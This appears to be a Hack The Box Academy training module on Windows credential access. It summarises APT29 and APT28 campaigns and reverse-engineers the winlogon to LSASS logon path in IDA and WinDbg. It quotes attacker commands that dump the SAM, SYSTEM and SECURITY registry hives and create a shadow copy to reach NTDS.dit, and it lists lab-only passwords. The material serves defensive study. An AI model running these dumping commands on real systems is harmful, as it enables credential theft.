<!-- htb-academy-module: 342 -->

# Introduction
---

[Credential Access (TA0006)](https://attack.mitre.org/tactics/TA0006/) covers adversary activity aimed at `stealing credentials, such as usernames and passwords`, to gain initial access or broaden control inside a target environment. In MITRE ATT&CK, attackers frequently acquire credentials using techniques like `keylogging` and `credential dumping`, and by going after common credential storage locations (for example, browser credential stores or operating system credential stores). The payoff can be significant: with `valid credentials`, an adversary can reach more systems and access sensitive data while fitting into normal authentication behavior, which often makes this activity harder to spot than malware-only operations. Stolen credentials also support follow-on objectives such as lateral movement and persistence, and they may allow attackers to `create additional accounts` or otherwise establish long-lasting access to meet long-term goals.

---
## Credential Access Attacks in the Wild

### Campaign C0024 - SolarWinds Compromise by APT29

The [SolarWinds Compromise](https://attack.mitre.org/campaigns/C0024/) was a large-scale, sophisticated supply chain intrusion attributed to [APT29](https://en.wikipedia.org/wiki/Cozy_Bear) and discovered in mid-December 2020. The attackers injected malicious code into the SolarWinds Orion build process, producing a trojanized Orion update that was distributed through SolarWinds’ normal update channel to customers. After initial access, they used additional intrusion methods such as password spraying, token theft, API abuse, and spearphishing, adapting their approach to each victim environment and the access paths available. The victim set spanned multiple sectors, including government, consulting, technology, and telecom, across North America, Europe, Asia, and the Middle East. This activity has also been referred to as the StellarParticle campaign in industry reporting.

According to MITRE ATT&CK, during the SolarWinds Compromise, the threat actor leveraged the following **OS Credential Dumping** sub-techniques ([T1003](https://attack.mitre.org/techniques/T1003/)):

- `T1003.002` (Security Account Manager): APT29 used the `reg save` command to save registry hives.
- `T1003.004` (LSA Secrets): APT29 used `reg save` to extract LSA secrets for offline access.  
- `T1003.006` (DCSync): APT29 used privileged accounts to replicate directory service data with domain controllers. 

The threat actor also abused [T1555.003](https://attack.mitre.org/techniques/T1555/003/) (Credentials from Password Stores: Credentials from Web Browsers) to steal users’ saved credentials from Google Chrome. In addition, CrowdStrike describes an MFA bypass by stealing Chrome cookies along with the related DPAPI material. The operator used administrative SMB access to targeted endpoints, copied the victim’s Chrome profile directories and DPAPI data, and then decrypted the cookies using DPAPI keys, either by leveraging the user’s Windows password or by using a DPAPI domain backup key stored on domain controllers. MITRE also documents cookie theft in this campaign as stealing Chrome browser cookies by copying targeted users’ Chrome profile directories ([T1539](https://attack.mitre.org/techniques/T1539/)).

Attack Mapping:  
- `T1539` (Steal Web Session Cookie): Cookie theft from Chrome profile data.
- `T1555.003` (Credentials from Web Browsers): Theft of saved credentials from Chrome.

In addition, MITRE reports that the SolarWinds operators relied on the following techniques that supported and enabled their credential access activity:

- [`T1110.003`](https://attack.mitre.org/techniques/T1110/003/) (Brute Force: Password Spraying): MITRE’s SolarWinds campaign description notes that password spraying was used as a follow-on method to compromise accounts.
- [`T1528`](https://attack.mitre.org/techniques/T1528/) (Steal Application Access Token): MITRE’s SolarWinds campaign description also highlights token theft. In ATT&CK, stealing application access tokens to access remote services without needing a password maps to `T1528`, which falls under the Credential Access tactic. 

### Campaign C0051 - APT28 Nearest Neighbor Campaign by APT28

The [APT28 Nearest Neighbor Campaign](https://attack.mitre.org/campaigns/C0051/) was carried out by [APT28](https://attack.mitre.org/groups/G0007/) from February 2022 through November 2024, targeting organizations and individuals with expertise on Ukraine. This campaign is notable for blending living-off-the-land activity with a Wi‑Fi proximity initial access method. APT28 daisy-chained compromises across nearby organizations, identified dual-homed systems (wired and wireless), enabled Wi‑Fi, and then used `compromised credentials` to connect into the target network.

According to MITRE ATT&CK, during the APT28 Nearest Neighbor Campaign, the threat actor used the following **OS Credential Dumping** sub-techniques (`T1003`):

- `T1003.002` (Security Account Manager): APT28 dumped the `SAM`, `SYSTEM`, and `SECURITY` registry hives using `reg save`.
- `T1003.003` (NTDS): APT28 dumped `NTDS.dit` by creating Volume Shadow Copies with `vssadmin`.

**Observed tooling / artifacts (snippets):**

```bat
:: Save registry hives for offline credential extraction
reg save hklm\sam sam.save
reg save hklm\system system.save
reg save hklm\security security.save
```

```bat
:: Create a Volume Shadow Copy to access NTDS.dit
vssadmin create shadow /for=C:
```

Attack Mapping:  
- `T1003.002` (OS Credential Dumping: Security Account Manager): Offline extraction using saved registry hives.
- `T1003.003` (OS Credential Dumping: NTDS): Domain credential theft by accessing `NTDS.dit` via Volume Shadow Copy creation with `vssadmin`.

The two examples above underscore a key reality: Credential Access is often a `pivotal` and `necessary` step in the attack chain lifecycle, mainly because it enables `privilege escalation` and `lateral movement`. 

The scope of this module is therefore to build a deep knowledge base around the low-level internals of the tooling and techniques commonly used to compromise credentials on Windows, as well as the operating system’s authentication and secret management mechanisms. This will also strengthen our understanding of credential access attack techniques and the telemetry sources, across multiple levels of abstraction, that can help detect these attacks more easily and more effectively. 

---
## Labs & Users

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">You are encouraged to note the following information, as you will need it later in this module.</p>
    </div>
</div>

#### VMs

For this module, you will have access to four VMs split across two domains.

| Domain | VM | Hostname | OS / Version | Role | Notes |
|---|---|---|---|---|---|
| `CORP.local` | `ACADEMY-CATA-CREDACCESS1` | `DC01` | Windows Server 2022 21H2 | Domain Controller (DC) |  |
| `CORP.local` | `ACADEMY-CATA-CREDACCESS2` | `DC02` | Windows Server 2022 21H2 | Domain Controller (DC) |  |
| `AGROCORP.local` | `ACADEMY-CATA-AGROCORPDC` | `AGROCORP-DC` | Windows Server 2025 24H2 | Domain Controller (DC) |  |
| `AGROCORP.local` | `ACADEMY-CATA-EMPWS` | `EMP-WS-01` | Windows 10 21H2 | Workstation | VBS + Credential Guard enabled |

Note that all reversing tasks will be performed on `ACADEMY-CATA-CREDACCESS1` using IDA Free.

#### Users

The users present across the different VMs and their credentials are as follows:

| Scope | Host / Domain | Username | Password | Notes |
|---|---|---|---|---|
| Local | `ACADEMY-CATA-CREDACCESS1` | `CORP\Administrator` | `Passw0rd!` |  |
| Local | `ACADEMY-CATA-CREDACCESS1` | `jake` | `P@ssw0rd` |  |
| Local | `ACADEMY-CATA-CREDACCESS2` | `CORP\Administrator` | `Passw0rd!` |  |
| Domain | `AGROCORP.local` | `AGROCORP\Administrator` | `Welcome1` | Domain Admin |
| Domain | `AGROCORP.local` | `AGROCORP\jake` | `StrongPassword123` | **Local Administrator** on `ACADEMY-CATA-EMPWS` |
| Domain | `AGROCORP.local` | `AGROCORP\msmith` | `APEstaartje@!` |  |


---
## Configuring Kernel Debugging and Starting a Debugging Session

Some sections require Windows kernel debugging. Of the four machines, only the kernel on `ACADEMY-CATA-CREDACCESS1` can be debugged.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">Please note that this module assumes completion of the <a href="https://academy.hackthebox.com/course/preview/introduction-to-dynamic-analysis-with-windbg">Introduction to Dynamic Analysis with WinDbg</a> module.</p>
    </div>
</div>

By default, debugging is disabled on `ACADEMY-CATA-CREDACCESS1`. You must enable it yourself and configure KDNET settings using `bcdedit`, as shown below. Set the static IP address of the `ACADEMY-CATA-CREDACCESS2` interface with the alias `Kernel Debugger`. Prefer using a port between 50000 and 60000.

```shell
C:\> bcdedit /debug on

C:\> bcdedit /dbgsettings net hostip:172.16.118.19 port:52000 key:f.f.f.f nodhcp
Key=f.f.f.f

C:\> bcdedit /dbgsettings
key                     f.f.f.f
debugtype               NET
hostip                  172.16.118.19
port                    52000
dhcp                    No
The operation completed successfully.
```

On `ACADEMY-CATA-CREDACCESS2`, open WinDbg and fill in the following settings to start the debugging session.

![](images/module-342-001.png)

Then reboot `ACADEMY-CATA-CREDACCESS1`:

```shell
C:\>  shutdown /r /t 0
```

After a short moment, the debugging session is established, and `ACADEMY-CATA-CREDACCESS2` can now debug the kernel of `ACADEMY-CATA-CREDACCESS1`. The first breakpoint should trigger in `winload.exe`.

```shell
<SNIP>
Using NET for debugging
Opened WinSock 2.0
Waiting to reconnect...
Connected to target 169.254.61.26 on port 52000 on local IP 172.16.118.19.
You can get the target MAC address by running .kdtargetmac command.
BD: Boot Debugger Initialized
Connected to Windows Boot Debugger 20348 x64 target at (Wed Apr 29 23:09:37.437 2026 (UTC - 7:00)), ptr64 TRUE
Kernel Debugger connection established.

************* Path validation summary **************
Response                         Time (ms)     Location
OK                                             C:\symflat
Symbol search path is: C:\symflat
Executable search path is: 
ReadVirtual() failed in GetXStateConfiguration() first read attempt (error == 0.)
Windows Boot Debugger Kernel Version 20348 UP Free x64
Primary image base = 0x00000000`009cf000 Loaded module list = 0x00000000`00be2be8
System Uptime: not available
Unable to load image winload.efi, Win32 error 0n2
winload!RtlCompareMemory+0x365:
00000000`00b914f5 cc              int     3
```

You can then continue with `g` until `ntoskrnl.exe` is loaded:

```shell
kd> g
<SNIP>
nt!DebugService2+0x5:
fffff807`3bc1ee15 cc              int     3

kd> lmmnt
Browse full module list
start             end                 module name
fffff807`3b800000 fffff807`3c847000   nt         (pdb symbols)          c:\symflat\ntkrnlmp.pdb\D801A9AFC0FB7761380800F708633DEA1\ntkrnlmp.pdb
```

---
## Debugging Symbols

The `ACADEMY-CATA-CREDACCESS2` machine (`DC02`) has no Internet access, so you cannot download symbols from the Microsoft symbol server. The PDBs for the Windows binary artifacts used in this module are stored in `C:\symflat` on `DC02`. 

```shell
C:\> dir C:\symflat

04/28/2026  12:56 AM    <DIR>          kdcsvc.pdb
04/28/2026  12:56 AM    <DIR>          KERBEROS.pdb
04/28/2026  12:56 AM    <DIR>          logoncontroller.pdb
04/28/2026  12:56 AM    <DIR>          logonui.pdb
04/28/2026  12:56 AM    <DIR>          LsaIso.pdb
04/28/2026  12:35 AM    <DIR>          lsasrv.pdb
04/28/2026  12:34 AM    <DIR>          lsass.pdb
04/28/2026  12:56 AM    <DIR>          msv1_0.pdb
04/28/2026  12:36 AM    <DIR>          ntkrnlmp.pdb
04/28/2026  12:56 AM    <DIR>          sspicli.pdb
04/28/2026  12:56 AM    <DIR>          sspisrv.pdb
04/28/2026  12:56 AM    <DIR>          winlogon.pdb
```

Once the debugging session has been established and started from `ACADEMY-CATA-CREDACCESS1`, you can configure the symbol path to point to `C:\symflat` as follows:

```shell
1: kd> .sympath C:\symflat
DBGHELP: Symbol Search Path: c:\symflat
Symbol search path is: C:\symflat
Expanded Symbol search path is: c:\symflat

************* Path validation summary **************
Response                         Time (ms)     Location
OK                                             C:\symflat
```

To reload the Windows kernel symbols, you can simply use the `.reload` command:

```shell
0: kd> .reload /f nt
DBGHELP: nt - public symbols  
        c:\symflat\ntkrnlmp.pdb\D801A9AFC0FB7761380800F708633DEA1\ntkrnlmp.pdb

```

When the debugging context is set to a specific process with `.process`, you can use `.reload` the same way with the `/user` flag and specify the process to reload for faster symbol loading. If you do not specify a process name, the debugger will iterate over all user-mode processes. Here is an example with `lsass.exe`, where we want to load its symbols (`lsass.pdb`) from `C:\symflat`:

```shell
0: kd> !process 0 0 lsass.exe
PROCESS ffffa8013f37f200
    SessionId: 0  Cid: 02c0    Peb: fe7c8d1000  ParentCid: 0220
    DirBase: 117694000  ObjectTable: ffff808359c38000  HandleCount: 1952.
    Image: lsass.exe


0: kd> .process /i /r /p ffffa8013f37f200
You need to continue execution (press 'g' <enter>) for the context
to be switched. When the debugger breaks in again, you will be in
the new process context.


0: kd> dx @$curprocess.Name
@$curprocess.Name : lsass.exe
    Length           : 0x9


0: kd> .reload /user /f lsass.exe
Target is not responding.  Attempting to reconnect...
DBGHELP: lsass - public symbols  
        c:\symflat\lsass.pdb\CABD6EC6401E86D2E2171575E7BF6F621\lsass.pdb
```

At this point, you have access to the full symbol set for `lsass.exe`, which enables operations such as setting breakpoints on functions.

```shell
0: kd> x lsass!Lsa*
00007ff6`af393c90 lsass!LsapMakePipeSD (void)
00007ff6`af393750 lsass!LsapLookupRpcInit (void)
00007ff6`af392670 lsass!LsapOpenKsec (void)
00007ff6`af393320 lsass!LsapCreateLsaExtension (void)
00007ff6`af3921f0 lsass!LsapRmServerThread (void)
00007ff6`af3946a0 lsass!LsapRmInitializeServer (void)
00007ff6`af391010 lsass!LsapCallRm (void)
00007ff6`af392600 lsass!LsapActivateRpcServer (void)
00007ff6`af392510 lsass!LsapStartExtensions (void)
00007ff6`af391180 lsass!LsaImpersonateKsecCaller (void)
00007ff6`af392e40 lsass!LsapLoadRequiredExtensions (void)
00007ff6`af392c60 lsass!LsapRegisterInterface (void)
<SNIP>
```

---
## Splunk Instances

The two machines, `ACADEMY-CATA-CREDACCESS1` and `ACADEMY-CATA-CREDACCESS2`, include a dedicated Splunk instance. This instance can be started by running the following command on both machines:

```shell
C:\> "C:\Program Files\Splunk\bin\splunk.exe" start
```

Splunk will allow you to test the presented detection rules and investigate and aggregate all collected data.

![Splunk Enterprise “New Search” with Sysmon query EventCode=1 ParentUser="NT AUTHORITY\\SYSTEM"; results table shows 3 process‑creation events on host WS‑1 where user SYSTEM runs powershell -nop -w hidden -enc … and cmd.exe /c powershell -nop -w hidden -enc … (encoded command shown).](images/module-342-002.png)


# Windows Logon Internals
---

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">For this section, you will need both the <code>ACADEMY-CATA-CREDACCESS1</code> and <code>ACADEMY-CATA-CREDACCESS2</code> machines. Scroll to the bottom of the section and click "<code>Click here to spawn the target system!</code>". Then, connect to the target IP over RDP using the provided credentials. Most of the actions and commands from this point through the end of the section can be reproduced on the target system, giving you a clearer and more complete understanding of the topics covered.</p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths in <code>ACADEMY-CATA-CREDACCESS1</code>:</u>

- **winlogon.exe**: `C:\Users\Administrator\Desktop\Reversing\winlogon.exe`
- **SspiCli.dll**: `C:\Users\Administrator\Desktop\Reversing\SspiCli.dll`
- **SspiSrv.dll**: `C:\Users\Administrator\Desktop\Reversing\SspiSrv.dll`
- **lsasrv.dll**: `C:\Users\Administrator\Desktop\Reversing\lsasrv.dll`

---

When a user logs on interactively, `winlogon.exe` coordinates the sign-in process and launches `LogonUI.exe` to display the logon interface and collect credentials (for example, a username and password, or a smart card or certificate). Those credentials are then passed to the Local Security Authority (LSA), implemented in `lsass.exe`, which validates them against the appropriate security database. For a **local logon**, `lsass.exe` verifies the credentials against the local SAM security database on the machine. For a **domain logon**, the same core credentials are used but also include Active Directory domain context, making `lsass.exe` able to authenticate the user against a centralized domain directory (typically by contacting a domain controller). In both cases, the goal is the same: confirming that the user is who they claim to be before granting access.

`LogonUI.exe` and `winlogon.exe` exchange user credential-related data through a mechanism known as [Credential Providers](https://learn.microsoft.com/en-us/windows/win32/secauthn/credential-providers-in-windows). [This Microsoft article](https://learn.microsoft.com/en-us/windows-server/security/windows-authentication/credentials-processes-in-windows-authentication) explains in detail how Credential Providers are used in the context of Windows authentication.

### Starting Point: `winlogon.exe`

Let’s dive into Windows logon internals. When Windows loads, it launches the `Winlogon` process, which is responsible for current user registry initialization and starting the user shell. To obtain credentials, `Winlogon` starts `LogonUI`, which calls credential providers (password, PIN, Windows Hello). Once the credential material is collected, `Winlogon` retrieves a handle to the [authentication package](https://learn.microsoft.com/en-us/windows/win32/secauthn/authentication-packages) by calling the `LSASS` function `LsaLookupAuthenticationPackage`. Available authentication packages are listed in the registry under `HKLM\SYSTEM\CurrentControlSet\Control\Lsa`.

![](images/module-342-004.png)

Then, `Winlogon` passes authentication information to the authentication package using the [LsaLogonUser](https://learn.microsoft.com/en-us/windows/win32/api/ntsecapi/nf-ntsecapi-lsalogonuser) function. To find out how this call is made by the `Winlogon` process, we can start analyzing the `winlogon.exe` binary by loading it into a disassembler (Ghidra/IDA). First, we need to find an import location. Go to the **Imports** subview and search for `LsaLogonUser`.

![](images/module-342-003.png)

Now, double-click on the import to follow the `LsaLogonUser` import in the Import Address Table (IAT).

```cpp
.idata:00000001400D30F8 ; NTSTATUS (__stdcall *LsaLogonUser)(HANDLE LsaHandle, PLSA_STRING OriginName, SECURITY_LOGON_TYPE LogonType, ULONG AuthenticationPackage, PVOID AuthenticationInformation, ULONG AuthenticationInformationLength, PTOKEN_GROUPS LocalGroups, PTOKEN_SOURCE SourceContext, PVOID *ProfileBuffer, PULONG ProfileBufferLength, PLUID LogonId, PHANDLE Token, PQUOTA_LIMITS Quotas, PNTSTATUS SubStatus)
.idata:00000001400D30F8                 extrn __imp_LsaLogonUser:qword
.idata:00000001400D30F8                                         ; CODE XREF: AuthenticateUser(_WLSM_GLOBAL_CONTEXT *,_SECURITY_LOGON_TYPE,void *,_CRED_PROV_CREDENTIAL *,_LUID *,void * *,_QUOTA_LIMITS *,void * *,ulong *,long *,long *,int *)+10E1↑p
.idata:00000001400D30F8                                         ; EasLogonS4UAux+2A5↑p
.idata:00000001400D30F8                                         ; DATA XREF: ...
```

To find where this import was referenced, right-click on the import **`extrn __imp_LsaLogonUser:qword`** and select **Jump to xref to operand** or simply press “x”.

<div style="text-align: center;">
  ![](images/module-342-006.png)
</div><br>

The Xrefs window will pop up with all identified references to this import, including information about the type of reference (read/write, call, etc.), its address, and the assembly instruction where it was used. We can see that the `LsaLogonUser` import is referenced in three functions: `__imp_load_LsaLogonUser` (resolves the import at runtime), `EasLogonS4UAux`, and `AuthenticateUser`. The `AuthenticateUser` function is the one we are most interested in.

<div style="text-align: center;">
  ![](images/module-342-005.png)
</div><br>

Double-click on the `AuthenticateUser` xref, and IDA will redirect you to the assembly IDA view at the corresponding xref address.

```text
<SNIP>

.text:0000000140021C85                 mov     [rsp+4E8h+AuthenticationInformationLength], eax ; AuthenticationInformationLength
.text:0000000140021C89                 mov     rax, [rsp+4E8h+var_3D8]
.text:0000000140021C91                 mov     [rsp+4E8h+AuthenticationInformation], rax ; AuthenticationInformation
.text:0000000140021C96                 mov     r9d, [rsp+4E8h+AuthenticationPackage] ; AuthenticationPackage
.text:0000000140021C9E                 mov     r8d, r13d       ; LogonType
.text:0000000140021CA1                 lea     rdx, [rsp+4E8h+DestinationString] ; OriginName
.text:0000000140021CA9                 mov     rcx, [rsp+4E8h+LsaHandle] ; LsaHandle
.text:0000000140021CB1                 call    cs:__imp_LsaLogonUser		<----
.text:0000000140021CB8                 nop     dword ptr [rax+rax+00h]
.text:0000000140021CBD                 mov     r9d, eax
.text:0000000140021CC0                 mov     rbx, [rsp+4E8h+var_448]
.text:0000000140021CC8                 mov     [rbx], eax
.text:0000000140021CCA                 mov     rcx, cs:WPP_GLOBAL_Control

<SNIP>
```

Use `View -> Open subviews -> Generate pseudocode` or press `F5` to get pseudo-C code, which should speed up binary analysis. Here, `LsaLogonUser` is called at line 684 of `AuthenticateUser`'s decompilation output.

```cpp
__int64 __fastcall AuthenticateUser(
        struct _WLSM_GLOBAL_CONTEXT *a1,
        unsigned int a2,
        void *a3,
        struct _CRED_PROV_CREDENTIAL *a4,
        struct _LUID *a5,
        void **a6,
        struct _QUOTA_LIMITS *a7,
        void **a8,
        unsigned int *a9,
        int *a10,
        int *SubStatus,
        int *a12)
{

	// <SNIP>


    v59 = LsaLogonUser(
            LsaHandle,
            (PLSA_STRING)&DestinationString,
            (SECURITY_LOGON_TYPE)a2,
            AuthenticationPackage,
            AuthenticationInformation,
            AuthenticationInformationLength,
            LocalGroups,
            &v111,
            ProfileBuffer,
            ProfileBufferLength,
            LogonId,
            Token,
            Quotas,
            SubStatus);


	// <SNIP>
```

The `LsaLogonUser` function is implemented inside `sspicli.dll`. If we load `sspicli.dll` onto IDA and search the `LsaLogonUser` function using the Functions subview, we discover that it is simply a wrapper for the internal function `SspipLogonUser`.

```cpp
NTSTATUS __stdcall LsaLogonUser(
        HANDLE LsaHandle,
        PLSA_STRING OriginName,
        SECURITY_LOGON_TYPE LogonType,
        ULONG AuthenticationPackage,
        PVOID AuthenticationInformation,
        ULONG AuthenticationInformationLength,
        PTOKEN_GROUPS LocalGroups,
        PTOKEN_SOURCE SourceContext,
        PVOID *ProfileBuffer,
        PULONG ProfileBufferLength,
        PLUID LogonId,
        PHANDLE Token,
        PQUOTA_LIMITS Quotas,
        PNTSTATUS SubStatus)
{
  return SspipLogonUser(
           (_DWORD)LsaHandle,
           (_DWORD)OriginName,
           LogonType,
           AuthenticationPackage,
           (__int64)AuthenticationInformation,
           AuthenticationInformationLength,
           (__int64)LocalGroups,
           (__int64)SourceContext,
           (__int64)ProfileBuffer,
           (__int64)ProfileBufferLength,
           (__int64)LogonId,
           (__int64)Token,
           (__int64)Quotas,
           (__int64)SubStatus);
}
```



Looking into the `SspipLogonUser` function, we will see that it checks the global variable `SecpLsaInprocDispatch`, at line 76, to check if the module is running inside the `LSASS` process's context.

```cpp
int __fastcall SspipLogonUser(
        __int64 a1,
        __int64 a2,
        unsigned int a3,
        int a4,
        __int64 a5,
        int a6,
        __int64 a7,
        __int64 a8,
        _QWORD *a9,
        __int64 a10,
        __int64 a11,
        _QWORD *a12,
        _OWORD *a13,
        __int64 a14)
{

	// <SNIP>

    if ( SecpLsaInprocDispatch )
    {
      LODWORD(v17.Pointer) = (*(__int64 (__fastcall **)(_QWORD, __int64 *, __int64, _QWORD, int, int *, __int64, __int64, int, _DWORD *, __int64, __int64 *, __int64, __int64, __int64 *, __int128 *))(SecpLsaInprocDispatch + 48))(
                               0i64,
                               v38,
                               a2,
                               a3,
                               a4,
                               &v32,
                               v27,
                               v26,
                               v15,
                               Value,
                               v25,
                               &v21,
                               v24,
                               v23,
                               &v22,
                               &v39);

	// <SNIP>
```

Otherwise, `SspipLogonUser` makes an RPC call using [NdrClientCall3](https://learn.microsoft.com/en-us/windows/win32/api/rpcndr/nf-rpcndr-ndrclientcall3) with opcode `12` (`0xC`).

```cpp
// <SNIP>

    else
    {
      v17.Pointer = NdrClientCall3(
                      (MIDL_STUBLESS_PROXY_INFO *)&sspirpc_ProxyInfo,
                      0xCu,
                      0i64,
                      Simple,
                      v38,
                      a2,
                      a3,
                      a4,
                      &v32,
                      v27,
                      v26,
                      v15,
                      Value,
                      v25,
                      &v21,
                      v24,
                      v23,
                      &v22,
                      &v39).Pointer;
      Simple = v17.Simple;

// <SNIP>
```

The [MIDL_STUBLESS_PROXY_INFO](https://github.com/tpn/winsdk-10/blob/master/Include/10.0.16299.0/shared/rpcndr.h#L1153-L1161) structure contains a pointer to `pStubDesc`, which contains information about the description of the remote interface.

```cpp
typedef struct _MIDL_STUBLESS_PROXY_INFO
    {
    PMIDL_STUB_DESC                     pStubDesc;
    PFORMAT_STRING                      ProcFormatString;
    const unsigned short            *   FormatStringOffset;
    PRPC_SYNTAX_IDENTIFIER              pTransferSyntax;
    ULONG_PTR                           nCount;
    PMIDL_SYNTAX_INFO                   pSyntaxInfo;
    } MIDL_STUBLESS_PROXY_INFO;

typedef MIDL_STUBLESS_PROXY_INFO  * PMIDL_STUBLESS_PROXY_INFO;
```

To find `pStubDesc`, double-click **`sspirpc_ProxyInfo`** and you should see the **`?sspirpc_StubDesc@@3U_MIDL_STUB_DESC@@B`** pointer to `StubDesc`.

```text
.rdata:0000000180020000 ?sspirpc_ProxyInfo@@3U_MIDL_STUBLESS_PROXY_INFO@@B dq offset ?sspirpc_StubDesc@@3U_MIDL_STUB_DESC@@B; pStubDesc.  <----
.rdata:0000000180020000                                         ; DATA XREF: HEADER:0000000180000224↑o
.rdata:0000000180020000                                         ; SspipLogonUser+259↑o ...
.rdata:0000000180020008                 dq offset unk_18002ECE2 ; ProcFormatString ; _MIDL_STUB_DESC const sspirpc_StubDesc
.rdata:0000000180020010                 dq offset unk_18002ECB8 ; FormatStringOffset
.rdata:0000000180020018                 dq offset unk_18002ECA0 ; pTransferSyntax
.rdata:0000000180020020                 dq 2                    ; nCount
.rdata:0000000180020028                 dq offset unk_180020410 ; pSyntaxInfo
```

Double-click on `StubDesc`, and the first offset should point to a structure of type [RPC_SERVER_INTERFACE](https://github.com/reactos/reactos/blob/20494b84efc05c6d9d5ac4cc1618fe4f1269c22e/sdk/include/psdk/rpcdcep.h#L101-L112).

```text
.rdata:00000001800204B0 ; struct _MIDL_STUB_DESC const sspirpc_StubDesc
.rdata:00000001800204B0 ?sspirpc_StubDesc@@3U_MIDL_STUB_DESC@@B dq offset unk_1800294E0
.rdata:00000001800204B0                                         ; DATA XREF: .rdata:_MIDL_STUBLESS_PROXY_INFO const sspirpc_ProxyInfo↑o
.rdata:00000001800204B0                                         ; .rdata:_MIDL_SERVER_INFO_ const sspirpc_ServerInfo↓o
.rdata:00000001800204B8                 dq offset MIDL_user_allocate
.rdata:00000001800204C0                 dq offset MIDL_user_free
.rdata:00000001800204C8                 dq offset unk_18003B000
```

Looking into `RPC_SERVER_INTERFACE`, we will discover that the RPC is made to `InterfaceId` `4f32adc8-6052-4a04-8701-293ccf2096f0`, which is implemented in `SspiSrv.dll`. `SspiSrv` is part of the Local Security Authority Subsystem Service and is hosted by `lsass.exe`.

```text
.rdata:00000001800294E0 ; RPC_SERVER_INTERFACE RPC_SERVER_INTERFACE_1
.rdata:00000001800294E0 RPC_SERVER_INTERFACE_1 dd 60h                  ; Length
.rdata:00000001800294E0                                         ; DATA XREF: .rdata:_MIDL_STUB_DESC const sspirpc_StubDesc↑o
.rdata:00000001800294E4                 dd 4F32ADC8h            ; InterfaceId.SyntaxGUID.Data1
.rdata:00000001800294E8                 dw 6052h                ; InterfaceId.SyntaxGUID.Data2
.rdata:00000001800294EA                 dw 4A04h                ; InterfaceId.SyntaxGUID.Data3
.rdata:00000001800294EC                 db 87h, 1, 29h, 3Ch, 0CFh, 20h, 96h, 0F0h; InterfaceId.SyntaxGUID.Data4
.rdata:00000001800294F4                 dw 1                    ; InterfaceId.SyntaxVersion.MajorVersion
.rdata:00000001800294F6                 dw 0                    ; InterfaceId.SyntaxVersion.MinorVersion
.rdata:00000001800294F8                 dd 8A885D04h            ; TransferSyntax.SyntaxGUID.Data1
.rdata:00000001800294FC                 dw 1CEBh                ; TransferSyntax.SyntaxGUID.Data2
.rdata:00000001800294FE                 dw 11C9h                ; TransferSyntax.SyntaxGUID.Data3
.rdata:0000000180029500                 db 9Fh, 0E8h, 8, 0, 2Bh, 10h, 48h, 60h; TransferSyntax.SyntaxGUID.Data4
.rdata:0000000180029508                 dw 2                    ; TransferSyntax.SyntaxVersion.MajorVersion
.rdata:000000018002950A                 dw 0                    ; TransferSyntax.SyntaxVersion.MinorVersion
.rdata:000000018002950C                 db 4 dup(0)
.rdata:0000000180029510                 dq offset ?sspirpc_DispatchTable@@3URPC_DISPATCH_TABLE@@B; DispatchTable ; RPC_DISPATCH_TABLE const sspirpc_DispatchTable
.rdata:0000000180029518                 dd 0                    ; RpcProtseqEndpointCount
.rdata:000000018002951C                 db 4 dup(0)
.rdata:0000000180029520                 dq 0                    ; RpcProtseqEndpoint
.rdata:0000000180029528                 dq 0                    ; DefaultManagerEpv
.rdata:0000000180029530                 dq offset ?sspirpc_ServerInfo@@3U_MIDL_SERVER_INFO_@@B; InterpreterInfo
.rdata:0000000180029538                 dd 6000000h             ; Flags
.rdata:000000018002953C                 db 4 dup(0)
```

We can confirm this at runtime by enumerating the RPC interfaces associated with `lsass.exe` and filtering on the UUID we just recovered. As expected, the interface `4f32adc8-6052-4a04-8701-293ccf2096f0` is associated with `SspiSrv.dll`, while `SspiCli.dll` contains the corresponding client-side stubs.

```powershell
PS C:\Users\Administrator> Get-RpcServer -ProcessId (Get-Process lsass).Id -ErrorAction SilentlyContinue | Where-Object { $_.InterfaceId -eq '4f32adc8-6052-4a04-8701-293ccf2096f0' }

Name        UUID                                 Ver Procs EPs Service Running
----        ----                                 --- ----- --- ------- -------
SspiCli.dll 4f32adc8-6052-4a04-8701-293ccf2096f0 1.0 1     0           False
SspiSrv.dll 4f32adc8-6052-4a04-8701-293ccf2096f0 1.0 16    0           False
```

To find which function corresponds to an RPC call with opcode `12`, let's load `sspisrv.dll` into IDA and locate the `SspiSrvInitialize` function. `SspiSrvInitialize` is responsible for SSPI RPC server registration via [RpcServerRegisterIf3](https://learn.microsoft.com/en-us/windows/win32/api/rpcdce/nf-rpcdce-rpcserverregisterif3).

```cpp
int __fastcall SspiSrvInitialize(__int64 a1)
{
  int LowBoxRpcSD; // eax
  int v3; // ebx
  void *v5; // rsi
  unsigned int v6; // eax
  RPC_STATUS v7; // ebx
  unsigned int v8; // ebx
  void *SecurityDescriptor; // [rsp+58h] [rbp+10h] BYREF

  SecurityDescriptor = 0i64;
  DebugDpfltrId = 138;
  DebugComponentName = "LSASSPI";
  DebugInfoLevel = 0;
  LowBoxRpcSD = LsapMakeLowBoxRpcSD(&SecurityDescriptor);
  v3 = LowBoxRpcSD;
  if ( LowBoxRpcSD >= 0 )
  {
    v5 = SecurityDescriptor;
    v6 = RpcServerUseProtseqEpW((RPC_WSTR)L"ncalrpc", 0xAu, (RPC_WSTR)L"lsasspirpc", SecurityDescriptor);
    v7 = v6;
    if ( v6 )
    {
      if ( DebugInfoLevel )
        LsapDebugOut(1i64, "SspiSrvInitialize: RpcServerUseProtseqEp failed: 0x%lx\n", v6);
      RtlFreeHeap(NtCurrentPeb()->ProcessHeap, 0, SecurityDescriptor);
      return I_RpcMapWin32Status(v7);
    }
    else
    {
      v8 = RpcServerRegisterIf3(&RPC_IF_HANDLE_1800052F0, 0i64, 0i64, 33i64, 1234, 0x100000, 0i64, v5);
      RtlFreeHeap(NtCurrentPeb()->ProcessHeap, 0, SecurityDescriptor);
      if ( v8 )
      {
        if ( DebugInfoLevel )
          LsapDebugOut(1i64, "LsapRPCInit: RpcServerRegisterIf2 failed: 0x%lx\n", v8);
        return I_RpcMapWin32Status(v8);
      }
      else
      {
        gLsapSspiExtension = a1;
        return 0;
      }
    }
  }
  else
  {
    if ( DebugInfoLevel )
      LsapDebugOut(1i64, "SspiSrvInitialize: failed to build RPC SD %#x\n", (unsigned int)LowBoxRpcSD);
    return v3;
  }
}
```

